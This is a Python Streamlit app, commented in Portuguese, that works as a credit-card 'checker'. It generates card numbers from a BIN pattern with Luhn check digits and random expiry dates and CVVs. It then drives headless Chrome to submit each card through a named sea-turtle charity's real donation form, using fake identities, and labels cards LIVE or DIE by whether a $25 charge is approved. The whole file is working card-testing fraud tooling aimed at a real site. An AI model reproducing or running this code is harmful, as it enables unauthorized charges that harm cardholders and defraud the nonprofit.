import streamlit as st
import random
import time
import base64
from faker import Faker
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By

# Configuração
st.set_page_config(page_title="Checker REAL - SeaTurtle", page_icon="🐢", layout="wide")
fake = Faker('en_US')

st.title("🐢 Checker Real - Etapa 1 e 2")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

def get_driver():
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.binary_location = "/usr/bin/chromium"
    service = Service("/usr/bin/chromedriver")
    return webdriver.Chrome(service=service, options=chrome_options)

# --- MOTOR DE CHECAGEM REAL ---
def checar_no_seaturtle(cc, mes, ano, cvv):
    driver = None
    try:
        driver = get_driver()
        driver.get("https://www.seaturtle.org/payform.shtml")
        time.sleep(3)
        
        # --- ETAPA 1: DADOS PESSOAIS E VALOR ---
        try:
            # Preenche Nome, Sobrenome e Email (baseado no seu print)
            driver.find_element(By.NAME, "x_first_name").send_keys(fake.first_name())
            driver.find_element(By.NAME, "x_last_name").send_keys(fake.last_name())
            driver.find_element(By.NAME, "x_email").send_keys(fake.email())
            
            # Tenta selecionar o valor de $25 ou o primeiro disponível
            radio_buttons = driver.find_elements(By.XPATH, "//input[@type='radio']")
            if radio_buttons:
                radio_buttons[0].click() # Clica no primeiro valor (geralmente $25)
            
            # Clica no botão de continuar/submit da primeira página
            submit_btn = driver.find_element(By.XPATH, "//input[@type='submit'] | //button[@type='submit']")
            submit_btn.click()
        except Exception as e:
            return "ERRO", f"Erro na Etapa 1: {str(e)[:50]}", driver.get_screenshot_as_base64()

        # --- ETAPA 2: PÁGINA DE PAGAMENTO (AUTHORIZE.NET) ---
        time.sleep(5) # Espera a página do banco carregar
        
        try:
            # Agora sim procuramos os campos do cartão
            driver.find_element(By.NAME, "x_card_num").send_keys(cc)
            driver.find_element(By.NAME, "x_exp_date").send_keys(f"{mes}{ano[-2:]}")
            driver.find_element(By.NAME, "x_card_code").send_keys(cvv)
            
            # Clica no botão final de pagamento
            driver.find_element(By.XPATH, "//input[@type='submit'] | //button[@type='submit']").click()
        except Exception as e:
            return "ERRO", f"Erro na Etapa 2: {str(e)[:50]}", driver.get_screenshot_as_base64()

        # --- RESULTADO ---
        time.sleep(8) # Tempo do banco processar
        resultado = driver.page_source.lower()
        
        if "approved" in resultado or "thank you" in resultado or "success" in resultado:
            return "LIVE", "Aprovado! Doação de $25 realizada.", None
        elif "declined" in resultado:
            return "DIE", "Recusado: Saldo insuficiente ou cartão inválido.", None
        else:
            return "DIE", "Erro no processamento do cartão.", None

    except Exception as e:
        return "ERRO", str(e)[:100], None
    finally:
        if driver:
            driver.quit()

# --- INTERFACE ---
input_db = st.text_area("Matriz/Cartão:", placeholder="554473xxxxxxxxxx|07|2029|xxx")
if st.button("🚀 INICIAR TESTE REAL"):
    if input_db:
        cc, m, a, c = processar_entrada(input_db)
        full = f"{cc}|{m}|{a}|{c}"
        
        with st.spinner("Processando as duas etapas da doação..."):
            status, msg, print_tela = checar_no_seaturtle(cc, m, a, c)
        
        if status == "LIVE":
            st.success(f"[LIVE] {full} -> {msg}")
        elif status == "DIE":
            st.error(f"[DIE] {full} -> {msg}")
        else:
            st.warning(f"[ERRO] {full} -> {msg}")
            if print_tela:
                st.image(base64.b64decode(print_tela), caption="Diagnóstico da falha")
